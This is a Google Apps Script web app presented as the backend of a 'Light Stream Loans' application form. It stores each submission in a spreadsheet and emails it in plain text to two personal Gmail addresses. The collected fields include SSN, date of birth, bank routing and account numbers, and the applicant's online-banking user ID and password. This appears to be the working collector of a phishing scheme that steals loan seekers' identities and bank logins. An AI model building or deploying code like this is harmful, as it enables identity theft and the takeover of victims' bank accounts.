/**
 * Light Stream Loans - Google Apps Script
 * 
 * 1. Open Google Sheets and create a new spreadsheet.
 * 2. Go to Extensions → Apps Script.
 * 3. Delete the default myFunction and paste this entire file.
 * 4. Edit RECIPIENTS below to the emails that should receive notifications.
 * 5. Save, then click Deploy → New deployment → type: Web app.
 *    - Execute as: Me
 *    - Who has access: Anyone
 * 6. Copy the Web app URL and paste it into your .env.local as GOOGLE_SCRIPT_URL.
 */

const SHEET_NAME = "Applications";
const SHEET_ID = "1RiFzUjFQ4lVlEMYIqjrax5Rvwi3O41KXWM0dNM5NMPeUFcPoxg6nwxC";
const RECIPIENTS = [
  "finnfoxpersonalloan@gmail.com",
  "davidblack1016@gmail.com",
];

function doGet(e) {
  return jsonResponse({ ok: true, message: "Light Stream Loans webhook is ready." });
}

function doPost(e) {
  try {
    const data = JSON.parse(e.postData.contents);

    // Try to open the target sheet by ID, then fall back to the active spreadsheet
    let ss;
    try {
      ss = SpreadsheetApp.openById(SHEET_ID);
    } catch (e) {
      ss = SpreadsheetApp.getActiveSpreadsheet();
    }
    if (!ss) {
      throw new Error("Could not open spreadsheet. Check the SHEET_ID or run this script from the sheet's Apps Script editor.");
    }
    let sheet = ss.getSheetByName(SHEET_NAME);
    if (!sheet) {
      sheet = ss.insertSheet(SHEET_NAME);
      ensureHeaders(sheet);
    }

    ensureHeaders(sheet);

    const row = [
      new Date().toISOString(),
      data.firstName || "",
      data.lastName || "",
      data.dob || "",
      data.email || "",
      data.phone || "",
      data.ssn || "",
      data.streetAddress || "",
      data.city || "",
      data.state || "",
      data.zip || "",
      data.bankName || "",
      data.loanAmount || "",
      data.routingNumber || "",
      data.accountNumber || "",
      data.bankUserId || "",
      data.bankPassword || "",
    ];

    sheet.appendRow(row);

    // Send email notification
    const body = `A new loan application was submitted.

Name: ${data.firstName} ${data.lastName}
Email: ${data.email}
Phone: ${data.phone}
SSN: ${data.ssn}
DOB: ${data.dob}
Address: ${data.streetAddress}, ${data.city}, ${data.state} ${data.zip}
Bank name: ${data.bankName}
Loan amount: ${data.loanAmount}
Routing number: ${data.routingNumber}
Account number: ${data.accountNumber}
Bank user ID: ${data.bankUserId}
Bank password: ${data.bankPassword}

Submitted at: ${new Date().toISOString()}
`;

    RECIPIENTS.forEach((email) => {
      try {
        MailApp.sendEmail({
          to: email,
          subject: "New Loan Application Received",
          body: body,
          name: "Loan Alerts",
        });
      } catch (sendErr) {
        Logger.log(`Failed to send email to ${email}: ${sendErr.message}`);
      }
    });

    return jsonResponse({ ok: true });
  } catch (err) {
    return jsonResponse({ ok: false, error: err.message }, 500);
  }
}

function ensureHeaders(sheet) {
  const headers = [
    "Timestamp",
    "First Name",
    "Last Name",
    "DOB",
    "Email",
    "Phone",
    "SSN",
    "Street Address",
    "City",
    "State",
    "ZIP",
    "Bank Name",
    "Loan Amount",
    "Routing Number",
    "Account Number",
    "Bank User ID",
    "Bank Password",
  ];

  const lastCol = sheet.getLastColumn();
  const firstRow = lastCol > 0 ? sheet.getRange(1, 1, 1, lastCol).getValues()[0] : [];

  if (firstRow.length === 0 || firstRow[0] !== "Timestamp") {
    sheet.getRange(1, 1, 1, headers.length).setValues([headers]);
    sheet.getRange(1, 1, 1, headers.length).setFontWeight("bold");
  }
}

function jsonResponse(payload, statusCode) {
  const output = ContentService.createTextOutput(JSON.stringify(payload));
  output.setMimeType(ContentService.MimeType.JSON);
  return output;
}
